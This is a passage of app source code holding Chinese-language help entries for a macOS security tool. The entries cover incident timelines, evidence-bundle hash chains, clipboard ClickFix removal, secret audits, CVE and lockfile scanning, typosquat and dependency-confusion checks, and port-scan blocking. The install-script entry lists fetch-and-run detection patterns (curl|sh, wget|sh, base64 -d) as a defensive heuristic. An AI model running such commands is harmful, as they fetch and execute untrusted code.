                • 默认值：首次激活 Pro 许可时自动开启。菜单：“恶意软件防护”→“定期日志审计 (Pro)”。
                """,
                recommendation: "收到通知后，把“确认”一行的命令粘贴到“终端”，即可查看对应的日志行。如果是您自己的操作（自己的 sudo、自己的登录失败），无需处理。"
            ),
            LocalizedEntry(
                id: "feat_containment_incident_timeline",
                title: "遏制事件历史（统一时间线·MITRE ATT&CK 分类）",
                summary: "将 ARP 欺骗、勒索软件诱饵文件、XProtect 联动阻断、未知端口自动阻止这 4 种自动响应汇总为一条时间顺序记录并保存在本机。可事后回顾何时发生了什么、如何响应以及何时解除。",
                details: """
                • 记录内容：发生时间、检测来源、严重程度、概要、进程名称和 PID（如可获取）、执行的响应、解除时间和解除原因（手动解除 / 超时自动解除 / 加入允许列表）。
                • MITRE ATT&CK：仅在能够确定对应关系时才附加技术 ID（ARP 欺骗 = T1557，诱饵文件删除或重命名 = T1485，加密 = T1486，其他篡改 = T1565）。不进行推测性分类。
                • 保存：`~/Library/Application Support/RoamSwitch/containment_incident_timeline.json`（最新 200 条）。不会向外部发送。
                • 可通过 MCP 工具 `get_incident_timeline` 获取此统一时间线（也可用于在 Air-Gap 期间借助本地 AI 调查原因）。各功能的单独历史也可通过 `get_canary_status`、`get_port_anomaly_incidents`、`get_runtime_threat_status` 查看。
                • 保存证据包时，该保存会作为检测记录之下的一条记录加入，检测记录则带有证据包名称及其 manifest 的 SHA-256。只有在已知触发记录的 ID 时才会建立关联，不会仅因时间相近而关联。`get_incident_timeline` 仅在存在时才附带 parentEventID、rootEventID 和 evidenceRefs。此外，`get_incident_timeline` 会把 evidenceRefs 所指的证据包与当前的锚链对照，并在 evidenceChecks 中返回结果（matches、bundle_missing、manifest_altered、ref_changed、chain_broken、not_anchored、unchecked）；引用与当前锚链不一致时，stale 为 true。
                • 记录文件无法读取时(损坏或没有权限),会显示为读取失败,而不是空列表(活动日志窗口,以及 `get_incident_timeline` 中 recordFile 为 unreadable)。损坏的文件会在写入下一条记录之前另存为 .bak(不会被覆盖或删除)。
                • 记录链：每条记录都带有上一条记录的哈希（prevHash，SHA-256）。若记录的一部分被改写或删除而导致链条对不上，活动日志窗口会显示横幅，`get_incident_timeline` 会在 chain 和 chainBreak 中指出。这只是警告，能读取的记录仍全部显示。由于没有密钥，无法分辨整个文件被重写的情况。
                • 监视中断：生成记录的检测在记录前 5 分钟到后 1 分钟之间输入中断（或当前正在中断）时，会加上 blindNear，活动日志中也会注明可能漏掉了相关事件。
                • 归并方式：`get_incident_timeline` 的 incidents 除了按由启动关系连到同一原因的进程和同一进程归并外，还会把同一来源地址（SSH 来源、端口扫描来源、反弹 Shell 的对端；60 分钟以内）和同一 SSH 会话（sshSession）的记录归为一起。归并是自动推测，并不证明是同一次攻击。
                """,
                recommendation: "发生自动阻断后，请结合此历史与通知历史进行确认，以帮助查明原因并防止再次发生。"
            ),
            LocalizedEntry(
                id: "feat_automation_safety",
                title: "受保护检测、维护时段、自动应对的记录与上限",
                summary: "必须由人确认的检测（受保护检测）在一处统一确定，其通知不会被拦下。所有自动阻断、暂停和隔离都会被记录并对照实际状态确认，超出所设自动应对范围的部分只作为建议。",
                details: """
                • 受保护检测：诱饵凭据（蜜罐令牌）被读取，以及 sudoers 与 sudoers.d、PAM（`/etc/pam.d/`）、root 的 authorized_keys 的变更。它们不受重复通知抑制、维护时段和自动纳入基线的影响。macOS 更新后的 PAM 变更也不会自动纳入，通知中会注明是在更新后发现的。只有“将重要文件的基准更新为当前状态…”会把它们纳入基线。
                • 维护时段：菜单“恢复与卸载”→“开始维护时段…”。可选 1、2 或 4 小时，必须填写原因。需要管理员密码，由特权辅助程序以 root 权限保存。在此期间，受保护检测以外的通知不显示横幅也不发声，只保留在通知历史中，结束时显示一次汇总。检测和自动应对不会停止。
                • 自动应对的记录：阻断 SSH 连接来源、阻断端口扫描来源、Air-Gap 隔离、暂停进程、锁定 Web 服务器账户，均由特权辅助程序在执行前后记录（`/Library/Application Support/RoamSwitch/action_journal.jsonl`，仅 root 可读写）。每次执行后重新读取 pf 规则（`pfctl -sr`）或进程状态，只有确实生效时才标记为完成。辅助程序中途重启时，会在启动时根据实际状态确认并补全记录。文件隔离由应用记录在自己的记录中。
                • 网络紧急恢复：先按从新到旧的顺序撤销已记录的网络应对（Air-Gap 隔离、SSH 来源阻断、端口扫描来源阻断），再恢复原有各项。已暂停的进程和已锁定的账户，从各自的界面恢复。
                • 自动应对的上限：菜单“恢复与卸载”→“自动应对的上限…”。设定自动执行的范围（不执行／最多到阻断来源／最多到暂停进程／最多到 Air-Gap 隔离）。超出的部分不执行，并通知“已将自动应对改为仅建议”（同一类每小时一次）。人工执行的应对不受限制。更改需要管理员密码。
                • 以上各项都无法由 AI 智能体（MCP）更改。
                """,
                recommendation: "如果已知施工或更新会使通知增多，请使用维护时段，结束后查看汇总和通知历史。"
            ),
            LocalizedEntry(
                id: "feat_forensic_evidence_bundles",
                title: "事件证据包与篡改检测",
                summary: "对勒索软件或运行时威胁被封堵时自动保存的证据包，事后用保存在证据包之外的链记录检查它们是否被改动。这是篡改检测，不是篡改防止。",
                details: """
                • 保存：封堵勒索软件或运行时威胁的同时，把进程列表、网络连接、监视文件夹中最近修改的文件，以及（如果能识别）可疑进程打开的文件，保存为 `~/Library/Application Support/RoamSwitch/incident-evidence/` 下的证据包。manifest.json 中包含每个文件的 SHA-256。不包含数据包捕获和进程内存。也会保存可疑进程的 TCP 和 UDP 套接字的地址、端口和状态(`process/network.json`,不包含传输的内容)。例外：如果开启可选的“事前抓包”（默认关闭，Pro），会保存最近几十秒的通信，每个数据包都在报头末尾截断（不含内容；`packet_preroll/`，附每个文件的 SHA-256）。抓包本身会把每个数据包的前 96 字节（报头，较短时还有内容的一小部分）只在最近很短的时间内写入只有 root 能读取的文件夹。
                • 关联：manifest.json 会写入触发本次保存的检测记录的 ID（仅在已知时）。在事件时间线中，检测记录可按名称指向此证据包。
                • 链：把证据包 manifest 的 SHA-256 连同上一行的哈希，逐行写入证据包之外的 `chain.log`（位于同一个 incident-evidence 文件夹，0600）。写入在刷到磁盘（F_FULLFSYNC）之后才确定。
                • 检查：只读的 MCP 工具 `get_forensic_evidence_bundles` 会为每个证据包返回 `integrity`。取值为 `verified`、`manifest_altered`、`artifact_altered:<名称>`、`artifact_missing:<名称>`、`not_anchored`（链建立之前的证据包，或其行被删除）、`chain_broken`（链在中途断开，可读部分中没有该证据包的行，因此无法检查）。还会返回整条链的 `chainOk`、`chainBrokenAt`，以及链中记录但已消失的证据包 `missingBundles`。
                • 起始标记与链头：新的日志以起始标记（证据包 `@genesis` 的一行）开头。在带有起始标记的日志中，标记之后采集却没有对应行的证据包会显示为 `anchor_removed`（该行被从末尾截掉）；标记之前的证据包仍为 `not_anchored`。`get_forensic_evidence_bundles` 和 `get_incident_timeline` 还会返回链头 `chainHead`（`seq` 为行数，`chain` 为最后一行的哈希）。请把它保存在这台 Mac 之外，之后作为 `witness`（`SEQ:HASH`）传回，`chainWitness` 即为 `consistent`、`truncated`（行数比之前少）、`diverged`（该行的哈希不同）、`invalid` 或 `chain_broken`。每条新行的链头也会写入系统日志（标签 `roamswitch-evidence`）。manifest 会记录采集耗时（`durationMs`）和每项证据完成的时间（`elapsedMs`）。
                • 链从中途开始不再衔接时：不会再向该日志追加行（以免掩盖是在哪里断开的）。该日志会以 `chain-broken-` 开头的名称保留，然后开始新的日志，并通知您一次。新日志的开头写有所保留日志的名称和 SHA-256。保留的日志不会被删除。原因是日志被改写，或是以前版本的缺陷（可能同时保存两个证据包）。`get_forensic_evidence_bundles` 和 `get_incident_timeline` 会在 `earlierBrokenLogs` 中列出保留的日志（`chainOk` 只针对当前使用的日志）。在保留日志断开处之后保存的证据包会显示为 `chain_broken`。保留的日志过多时不会开始新的日志，请按通知所述将其移到其他文件夹。
                • 限制：这是篡改的“检测”，不是“防止”。能同时改写文件夹和日志的人，可以编造出前后一致的历史。
                """,
                recommendation: "对 `integrity` 不是 `verified` 的证据包，在将其作为证据使用之前，请先检查文件夹是否被改动。链建立之前的证据包也会显示 `not_anchored`。"
            ),
            LocalizedEntry(
                id: "feat_security_activity_log",
                title: "安全活动日志(搜索·筛选·时间线图表横向查看所有事件)",
                summary: "将遏制事件历史与已确认的邮件附件恶意软件检测结果统一到一个画面中,可通过关键字搜索、分类/严重程度筛选,并通过时间序列图表下钻查看。",
                details: """
                • 打开方式:菜单「Mac 安全综合诊断」→「📈 安全活动日志…」。
                • 数据来源:遏制事件历史(feat_containment_incident_timeline,最新200条)与网页邮件下载防护(feat_webmail_download_guard)中已确认的恶意软件检测结果的合并列表。
                • 筛选条件:分类(ARP欺骗、勒索软件诱饵文件、XProtect联动Air-Gap、端口异常、ClickFix、执行记录、勒索软件熵值检测、蜜罐凭据、浏览器凭据访问监视、反向Shell检测、网络设置变化监控、危险下载)、严重程度(全部/info/warning/critical)、时间范围(过去24小时/过去3天/过去7天/所有时间)、自由文本搜索(对概要、详情、分类名称进行不区分大小写的子串匹配)。
                • 时间序列图表:以柱状图显示所选时间范围内的检测件数——时间跨度在72小时以内时按小时分组,超过则按天分组,自动切换。点击某根柱子可将列表缩小到该时间段,再次点击可取消。
                • 显示上限:最多显示最新500条(超出时会显示提示信息并建议缩小筛选范围)。
                • 导出:CSV导出(Pro)。 在 CSV 导出（通知历史、日志审计、活动日志、CVE 扫描等）中，以 =、+、-、@、制表符或回车符开头的单元格前会加上 '，避免表格软件把它当作公式执行（npm 的 @scope/pkg 前也会加 '）。
                • 与相似画面的区别:「Mac 安全日志审计」针对的是另一个数据来源——macOS自身的统一日志(sudo、SSH、Gatekeeper、XProtect)。「通知历史」是RoamSwitch发送过的所有通知横幅的7天记录。本画面是唯一可以横向搜索RoamSwitch自身遏制判断的地方。
                """,
                recommendation: "在发生自动阻断后用它回顾发生了什么,或按分类、时间范围比较检测趋势。"
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "通知历史记录（过去7天）",
                summary: "将 RoamSwitch 发送的所有通知保存 7 天，便于事后查看错过的警告。像 EICAR 测试签名检测这类不发出通知、仅记录到历史中的事件，也可以在这里查看。免费版即可使用。",
                details: """
                • 打开方式：菜单「Mac 安全综合诊断」→「🔔 通知历史…」。
                • 保存期限：7 天。每次记录新通知时会自动删除旧记录。
                • 记录内容：时间、标题、正文。包括威胁警报、链接保护的连接事件、ClickFix 与机密密钥检测、各类自动阻断等。
                • EICAR 测试签名：业界标准的无害测试文件并非真正的威胁，因此既不隔离也不阻止，也不显示通知横幅，仅记录到历史中（下载保护、快速扫描、定期扫描均相同）。
                • 语言：标题和正文以应用当前选择的语言显示，而不是记录时的语言。防护级别的切换和看门狗自动重启的通知也会保留。在支持此功能之前记录的通知保持记录时的语言。
                • 也可以通过 MCP 工具 `get_notification_history` 让 AI 查看。
                • 同类警告：只有端口号、地址等数值不同的同类警告，每 10 分钟只显示一次横幅并发出一次声音。未显示的警告也每次都会记入此历史。受保护检测（feat_automation_safety）和隔离状态的通知不受此限制。
                """,
                recommendation: "如果在外出或工作时错过了通知，请在通知历史中查看内容。"
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "剪贴板保护（防止误粘贴 API 密钥 & 删除 ClickFix 命令）",
                summary: "仅在本机监视剪贴板，检测到复制了 API 密钥或私钥时发出误粘贴警告。如果复制了诈骗网站企图让您执行的恶意命令（ClickFix），会自动从剪贴板中删除。免费版默认开启。",
                details: """
                • 监视：约每 1 秒检查一次剪贴板的变化。内容不会发送到外部，也不会保存原始数据。
                • 检测的密钥：OpenAI、Anthropic、GitHub、AWS、HuggingFace、Google AI / Gemini、Slack、Stripe 的 API 密钥和令牌，以及 RSA / SSH 私钥。此外还包括加密钱包助记词（BIP39）和比特币私钥（WIF/BIP32），两者均经过校验和验证以降低误报。
                • 机密密钥的情况：仅发出「剪贴板中检测到机密密钥」通知（由于可以通过吊销并重新签发密钥进行事后处理，因此不会删除）。
                • ClickFix 命令的情况：发出「剪贴板中检测到可疑命令」通知，并立即清空剪贴板。不仅是终端，在粘贴到 Script Editor、Spotlight 等任何位置之前都能拦截。可补充基于 Shell 历史记录的 feat_clickfix_guard。
                """,
                recommendation: "复制 API 密钥后，请注意粘贴到 AI 聊天或网页表单的目标位置。如果误分享了密钥，请立即吊销并重新签发。"
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "机密信息与 API 密钥泄露手动审计（粘贴文本诊断 & 文件夹批量扫描）",
                summary: "按需使用的审计工具，支持粘贴文本即时诊断和递归扫描整个文件夹。会显示行号、已打码的字符串以及各类密钥的吊销步骤。免费版即可使用。",
                details: """
                • 打开方式：菜单「恶意软件防护」→「🔑 手动审计机密信息/API 密钥泄露…」，或 MCP 工具 `audit_secrets`（指定 `text` 或 `path`）。
                • 检测方式：基于正则表达式和香农熵的评分。检测到的值会打码显示。
                • 文件夹扫描：自动排除 `.git`、`node_modules`、`target`、`vendor`、`dist`、`build`、`__pycache__`、`venv`。超过 2MB 的文件和二进制文件会被跳过。
                • 权限说明：选择桌面、下载等受保护文件夹时，会在 macOS 权限对话框出现之前（仅首次）显示说明，解释需要访问的原因以及 Zero Telemetry 设计。
                • `audit_secrets` 在指定目录时有可选的布尔参数 `include_build_output`。文件夹的递归扫描为避免重复报告生成物而不检查 dist 和 build，因此网站公开的文件之前没有被检查。把 `include_build_output` 设为 true 后，还会读取项目的 dist、build、out、.next/static, .output/public, .svelte-kit/output、public、static（都没有时读取该文件夹本身），查找内嵌的 API 密钥、私钥和加密资产密钥、JWT，以及不应出现在生产环境中的 source map（.map 文件），并在结果中加入 `buildOutput`。发现的值只显示前 4 个字符和长度。上限为单个文件 5 MB、总计 200 MB、20,000 个文件。符号链接只有在指向文件夹内部时才会跟随。
                • 处理在独立线程中进行，不会阻塞界面。不会向外部发送任何内容。
                """,
                recommendation: "可在公开代码仓库之前，或将代码粘贴到 AI 聊天之前，用于批量检查。"
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "软件包CVE比对（Homebrew + npm / PyPI / crates.io 等 7 个生态系统·Zero Telemetry）",
                summary: "将已安装的 Homebrew 软件包，以及指定项目文件夹中的依赖锁定文件，与本机保存的已知 CVE 映射进行比对。扫描本身完全不进行网络通信。免费版即可使用。",
                details: """
                • 打开方式：菜单「恶意软件防护」→「📦 软件包CVE比对（Homebrew）…」。依赖关系请在「依赖关系」标签页中添加项目文件夹。
                • Homebrew：将 `brew list --versions` 的结果与根据 NVD 实际数据生成的 formula→CPE 对应表进行比对。检测结果会附带可信度（confirmed = 经验证的对应表 / gray = 未经验证的关键词匹配，可能存在误报）。
                • 依赖关系：解析 package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml，并与 npm、PyPI、crates.io、RubyGems、Packagist、Go、Maven 的已知 CVE 映射（源自 OSV.dev，CVSS 7.0 以上）进行比对。
                • 数据分发：CVE 映射约每周一次从签名清单中以仅接收方式获取。尚未获取时会显示「未获取」，且不会检测出任何内容。
                • MCP 工具：`run_package_cve_scan`（Homebrew）和 `run_package_cve_scan_languages`（依赖关系，`watchedFolders` 参数）。
                • 什么都没检查时:没有 Homebrew、brew 失败或没有软件包时,窗口会显示灰色的“什么都没有检查”,而不是绿色的“未发现”(`run_package_cve_scan` 的 homebrewInventory 为 brew_missing 或 brew_failed)。CVE 数据更新失败时,窗口和菜单会显示上次成功更新的时间和失败原因,`get_guard_status` 的 feedUpdates 中也有。
                • 更新停止时:如果更新程序对正在使用的数据超过一周没有检查(每周只获取一次的两个 CVE 映射表为两周;检查失败也算检查过),菜单会显示一行警告,写明该数据的名称和最后一次检查的时间。在 `get_guard_status` 中,signedUpdates 为 off(原因 state_stale),该数据在 feedUpdates 中为 stale: true。对象是软件包 CVE 映射表和 Web 规则、链接保护自动更新开启(Pro)时的链接名单,以及主动扫描开启时的主动扫描 CVE 映射表。重新启动 RoamSwitch 会立即检查。从未检查过的数据不算已停止,窗口会显示尚未更新。
                • 自动检查（Pro，默认开启）：无需打开窗口或使用 MCP，在已登记项目文件夹的锁定文件写入平静后、启动不久以及每天一次，自动检查依赖中是否有 CISA 已确认被利用（KEV）或 EPSS 在 0.9 以上、且没有有效期内风险接受覆盖的漏洞，并发出通知（CVE 映射表和 KEV 列表每天更新，所以未改动的锁定文件也可能变为受影响）。不会发送任何数据。每次检查最多一条通知，已通知的内容不会重复（修复后再次出现会重新通知）。没有 CVE 映射表的生态系统视为未检查，不会通知；未登记文件夹时什么都不做（原因 no_folders_registered）。可用菜单中的“自动检查依赖漏洞 (Pro)”关闭，状态显示在 `get_guard_status` 的 dependencyWatch 中。Linux 版有相同功能（由守护进程执行，不区分 Pro）。
                • Node.js 本体:也会检查 Homebrew 和 MacPorts 都不管理的 Node.js(官方安装程序、nvm、fnm、Volta、asdf、mise、n,以及 /opt 等位置的 tarball)。版本不运行二进制文件而直接读取,以 `node <版本>` 的形式加入 Homebrew 列表,并与同一映射中 node 的行比对。没有 Homebrew 的 Mac 上,找到的部分也算作“已检查”。
                • PHP 本体:也会检查 Homebrew 和 MacPorts 都不管理的 PHP(MAMP、XAMPP、/usr/local 或 /opt 下的 tarball 与源码编译、phpbrew、asdf、phpenv、mise)。版本不运行二进制文件而直接读取,以 `php <版本>` 的形式加入 Homebrew 列表,并与同一映射中 php 的行比对。
                • 分级：MCP 结果中的每条检出都带有 tier（kev = 列于 CISA 的 KEV，epss_high = EPSS 为 0.9 以上，info = 其他）。指定 `format: "sarif"` 可输出 SARIF 2.1.0 格式。
                """,
                recommendation: "请定期运行 Homebrew 扫描，并将开发中的项目登记到依赖关系标签页，尽早更新含有严重 CVE 的软件包。"
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "依赖锁定文件篡改监控 (Lockfile FIM, Pro)",
                summary: "通过 SHA-256 基线持续监控 package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json，检测经由 CI 或供应链的外部篡改。仅限 Pro。",
                details: """
                • 打开方式：在菜单栏「🔔/✅ 定期监控依赖锁定文件是否被篡改 (Pro)」项中切换。
                • 监控对象：与软件包CVE比对「依赖关系」标签页中登记的相同项目文件夹内的 package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json。不新增独立的监控文件夹列表。
                • 检测方式：通过 CryptoKit 进行 SHA-256 基线差分比对，结合 FSEvents 近实时检测与每小时一次的兜底扫描。
                • 通知紧急程度：若检测时 npm/yarn/pnpm 本身正在运行，会记录到通知历史中并以静默方式通知；未运行时的篡改则为常规紧急通知。无论哪种情况，检测本身都必定执行。
                • 若 Pro 许可证失效将自动停用。
                • 接受更改:基准不会自动更新。如果是你自己做的更改(例如 npm install),请在菜单栏选择“将锁文件基准更新为当前状态…”,当前状态就会成为基准。已通知的更改会被保存,重启应用后不会重复同一通知。
                • 没有登记任何监视文件夹时,什么也不会监视。菜单项会显示“未登记监视文件夹”,`get_guard_status` 中该防护为 off(原因 no_folders_registered)。请在“软件包CVE比对”中登记项目文件夹。
                """,
                recommendation: "建议将重要项目登记到软件包CVE比对的「依赖关系」标签页中，并保持此功能开启（启用 Pro 后默认开启）。"
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "安装脚本清单 (npm package.json 生命周期脚本, Pro)",
                summary: "列出 node_modules 下 package.json 声明的 preinstall/install/postinstall/prepare 脚本。目的是让 npm install 时无条件执行的代码可见，并非威胁判定。仅限 Pro。",
                details: """
                • 打开方式：菜单「恶意软件防护」→「📦 软件包CVE比对（Homebrew）…」→「安装脚本 (npm) (Pro)」标签页。扫描对象与「依赖关系」标签页相同。
                • 扫描范围：node_modules 下一层（@scope/ 软件包再多一层）。绝不深入软件包自身嵌套的 node_modules。
                • 仅供参考的危险标记：匹配 curl|sh、wget|sh、eval(、base64 -d、node -e 的命令会显示 ⚠️ 标记——这只是轻量级启发式判断，并非定论，许多合法脚本（如原生模块构建）也会命中。
                • 完全不进行任何网络连接，也绝不执行脚本——纯粹的静态清单展示。
                • 与已确认状态的差异：点击「将当前状态标记为已确认」，会记录此刻各软件包的状态（脚本内容只记录哈希，以及是否带有已编译代码）。从下一次获取列表起，会显示此后增加了安装时运行的代码的软件包：新增脚本、脚本内容发生变化、新增已编译代码（`binding.gyp`、`.node`、`.so`、`.dylib`、`.dll`、可执行文件），以及带有其中任一项的新软件包。已消失的脚本和软件包不会显示。只有人才能标记为已确认，获取列表和 MCP 工具都不会这样做（MCP 的结果带有 `drift` 和 `baselineAcceptedAt`）。记录保存在 `~/Library/Application Support/RoamSwitch/package_install_baseline.json`（权限 0600）。
                • MCP 工具：`run_package_lifecycle_script_scan`（`watchedFolders` 参数，仅限 Pro）。
                • 自动检查(Pro,默认开启):即使不使用窗口或 MCP,也会在已登记项目文件夹中的 package.json、锁文件或 node_modules/.package-lock.json 变化并安静下来后、启动后不久以及每天一次,自动检查安装时运行的代码是否增加,以及依赖名称是否与知名软件包相似,并发出通知(不联网,也不执行任何内容)。没有已确认状态的文件夹不会比较,只会提示一次“请确认并记录”。只有人可以将状态标记为已确认,自动检查不会改动该记录。可通过菜单项关闭。
                """,
                recommendation: "对标有 ⚠️ 的脚本，请逐一确认该软件包是否确实需要执行此操作。对不熟悉软件包的 postinstall 脚本请格外留意。"
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "npm 签名/来源验证 (npm audit signatures，选择性启用，Pro)",
                summary: "与 npm 注册表通信，验证已安装软件包的签名/来源。这是 RoamSwitch 中唯一与 npmjs.com 通信的功能——默认关闭，需要明确选择性启用并在每次运行时确认。仅限 Pro。",
                details: """
                • 启用方式：「📦 软件包CVE比对」→「npm 签名验证（选择性启用）(Pro)」标签页中的"启用 npm 签名验证"开关。这仅会解锁每个项目文件夹的「运行审计」按钮，本身不会发送任何内容。每次运行都会以"要与 npm 注册表通信吗？"进行确认。
                • 执行内容：以目标文件夹为工作目录运行 `npm audit signatures`，与 npm 注册表 (registry.npmjs.org) 通信。这是 RoamSwitch 中唯一与 npmjs.com 通信的功能。
                • 输出：原样显示 npm 命令的输出（绝不自行解读或定论）。若退出码非零，或输出中包含 "invalid"/"missing registry signature" 等字样，会显示轻量级的注意提示。
                • 若找不到 npm 命令，会显示提示安装 Node.js/npm 的信息。
                • MCP 工具：`run_npm_audit_signatures`（`directory` 参数，Pro 与选择性启用开关的双重限制）。 `directory` 仅接受在 RoamSwitch 中登记的项目文件夹内的路径。npm 运行时将注册表固定为 registry.npmjs.org，忽略用户/项目的 npm 配置，并设有 90 秒超时。
                """,
                recommendation: "仅在部署前的依赖审计，或怀疑发生供应链入侵的事件调查时启用即可，无需始终保持开启。"
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "npm/pnpm 安装沙箱执行 (roamswitch-npm, Pro)",
                summary: "这是一个真正进行干预的包装器,而非仅做检测——仅将 preinstall/install/postinstall/prepare 脚本的执行限制在禁止联网的沙箱(sandbox-exec)中,实际代为执行安装。仅限 Pro 版。",
                details: """
                • 启用方法: 在「📦 软件包CVE比对」→「沙箱安装 (npm/pnpm) (Pro)」标签页点击「安装」按钮,即可将命令行包装器 `roamswitch-npm` 放置到 ~/Library/Application Support/RoamSwitch/bin/。
                • 两阶段流程: ①下载阶段照常联网执行 `npm install --ignore-scripts` / `pnpm install --ignore-scripts`。②脚本执行阶段在设有 `(deny network-outbound)` 的 sandbox-exec 配置文件下执行 `npm rebuild` / `pnpm rebuild`(若根目录声明了 prepare,还会执行 `run prepare`)。
                • 沙箱方式: Linux 版采用 bwrap 进行文件系统限制,但 macOS 没有同等技术,因此改为采用已在实机验证可行的网络阻断(`(allow default)` + `(deny network-outbound)`)。不限制文件读写与子进程的启动。
                • Shell 别名: 可在 shell 配置文件中追加两行别名,让 `npm`/`pnpm` 经由包装器执行(可选,仅追加,不更改现有内容)。
                • 预览: 执行前可列出项目文件夹的生命周期脚本清单(与「安装脚本清单」功能使用相同的扫描器)。
                • 若 sandbox-exec 不可用或执行失败,绝不会默默回退到不加沙箱的执行。不支持 yarn。没有 GTK/MCP 工具——这是一个从终端使用的命令行工具。
                """,
                recommendation: "对于包含陌生软件包的项目,或从外部来源获取的项目,建议使用 `roamswitch-npm install` 代替常规的 npm/pnpm install。"
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "打字仿冒检测 (npm/pnpm package.json, Pro)",
                summary: "将 package.json 的依赖名称与知名 npm 包名列表进行编辑距离(Levenshtein 1~2)比对，检测 expres→express、loadash→lodash 这类可能的打字仿冒。应用本身完全不为此进行网络连接。仅限 Pro 版。",
                details: """
                • 范围：仅限项目自身 package.json 的 dependencies/devDependencies/optionalDependencies（peerDependencies 不在范围内）。node_modules（已安装的传递依赖）也刻意不在范围内——打字错误产生于人类将依赖添加到 package.json 的那一刻。
                • 比对逻辑：标准的 Levenshtein 距离动态规划实现，将每个依赖名称与知名 npm 包名列表比对。带作用域的包（`@scope/pkg`）以其基础名称（`pkg`）比较。长度差超过 2 的候选会被低成本预过滤跳过。阈值为：知名名称长度 8 个字符以上时允许距离最多为 2，更短则仅允许距离 1。
                • 去掉 js 后缀的比对：名称以 `js` 或 `.js` 结尾的依赖名（nodemonjs、zustand.js 等），也会在去掉该后缀后，与去掉后缀的知名包名比对（加上后缀会使直接的编辑距离超过阈值）。只有被检查的名称需要带后缀：真正的 `chart` 或 `core` 不会被视为 `chart.js` 或 `core-js` 的仿冒名。以 `-js`、`_js` 结尾的名称（postcss-js 等）不在这第二次比对的范围内。
                • 列表保持更新的方式：用于比对的热门包名列表由 `PackageCveMapUpdater` 通过与 CVE 映射相同的约每周一次、仅接收、Ed25519 签名验证的清单进行分发（构建时内嵌种子加两层覆盖，优先采用 `mapVersion` 较新的一方）。无需等待应用发布即可更新该列表。
                • 这是参考信息，并非定论——已知的许可清单会部分排除一些正规的相似软件包（如 preact），但并不完整。
                • 开启方式：「📦 软件包CVE比对」→「打字仿冒检测 (Pro)」标签页，针对与「依赖关系」标签页相同的项目文件夹。MCP：`run_typosquat_scan`（`watchedFolders` 参数，仅限 Pro）。
                • 自动检查(Pro,默认开启):即使不使用窗口或 MCP,也会在已登记项目文件夹中的 package.json、锁文件或 node_modules/.package-lock.json 变化并安静下来后、启动后不久以及每天一次,自动检查安装时运行的代码是否增加,以及依赖名称是否与知名软件包相似,并发出通知(不联网,也不执行任何内容)。没有已确认状态的文件夹不会比较,只会提示一次“请确认并记录”。只有人可以将状态标记为已确认,自动检查不会改动该记录。可通过菜单项关闭。
                """,
                recommendation: "请对任何标记 ⚠️ 的依赖逐一核实是否确实是拼写错误——尤其要留意陌生的软件包名称。"
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "依赖来源检查 (pip / npm, Pro)",
                summary: "读取项目文件,查找会造成依赖混淆(同名公开软件包取代私有软件包)的设置:pip 的 extra-index-url,以及来自私有注册表但没有被 .npmrc 固定的 npm 作用域。",
                details: """
                • 报告内容：①`pip_extra_index_url`——requirements*.txt、pip.conf、pyproject.toml 或 uv.toml 中的 `--extra-index-url` / `extra-index-url` 行。pip 会同时查询该来源和 PyPI 并选取最高版本，因此同名且版本更高的公开软件包会被选中。②`npm_scope_not_pinned`——npm 锁文件（package-lock.json、npm-shrinkwrap.json、yarn.lock v1、pnpm-lock.yaml）从 npmjs.org 以外的注册表安装某个 @作用域 的软件包，而项目内、直到已登记文件夹的上级目录或主目录中的任何 .npmrc 都没有用 `@作用域:registry=` 指定它。
                • 不做的事：不会向注册表查询名称能否被抢注，不发送任何网络请求，也不执行任何内容。结果是对设置的警告，不是攻击成立的证据；即使这些名称只存在于私有来源，也会列出。URL 中的凭据会被丢弃，只显示主机名。
                • 不在范围内：来自私有注册表的无作用域 npm 软件包（.npmrc 无法固定）、yarn Berry 锁文件（不记录来源）、Poetry 的 source、uv 的 `[[tool.uv.index]]`，以及非 http(s) 的索引 URL。
                • 开启方式：「📦 软件包CVE比对」→「依赖来源 (Pro)」标签页，针对与「依赖关系」标签页相同的项目文件夹。MCP：`run_dependency_source_scan`（`watchedFolders` 参数，仅限 Pro）。
                """,
                recommendation: "pip 建议用 `--index-url` 指定一个镜像 PyPI 的私有索引，而不是 `--extra-index-url`。npm 请为每个私有作用域在项目的 .npmrc 中添加 `@作用域:registry=<你的注册表>`。"
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "入站端口扫描检测 (自动封锁, Pro)",
                summary: "检测在短时间(5分钟)内连接了多个不同端口(15个以上)的来源IP并发出通知(这是nmap/masscan等侦察工具的典型特征)。检测到的扫描来源默认会被自动封锐10分钟。仅限 Pro。",
                details: """
                • 工作原理：具有特权的Helper通过`tcpdump -i pflog0`监控pf(数据包过滤器)日志，检测在短时间窗口内到达足够多不同目标端口的来源IP。判定仅基于日志记录，绝不会更改或检查通信内容本身。对应Linux版的`port_scan_detect.rs`(nftables `log` + `journalctl`)。
                • 自动封锁：检测到的扫描来源会通过`PFRulesetCoordinator`加入pf规则，默认封锐10分钟。自动封锁可独立于检测功能本身单独开关。
                • 通知：每次检测(及封锁)都会发送macOS通知，并记录到统一的事件时间线中。
                • 开启方式：菜单栏 → 「端口与设备监控」 → 「🔍 入站端口扫描检测 (Pro)」。开启和关闭都会先弹出确认对话框。激活 Pro 时会自动开启（您手动关闭的选择会被保留）。特权辅助程序尚未获批时不会发生任何事，获批后会自动开始。仅自动封锁可在同一菜单中通过「自动封锁入站端口扫描来源 (10分钟)」单独关闭。
                """,
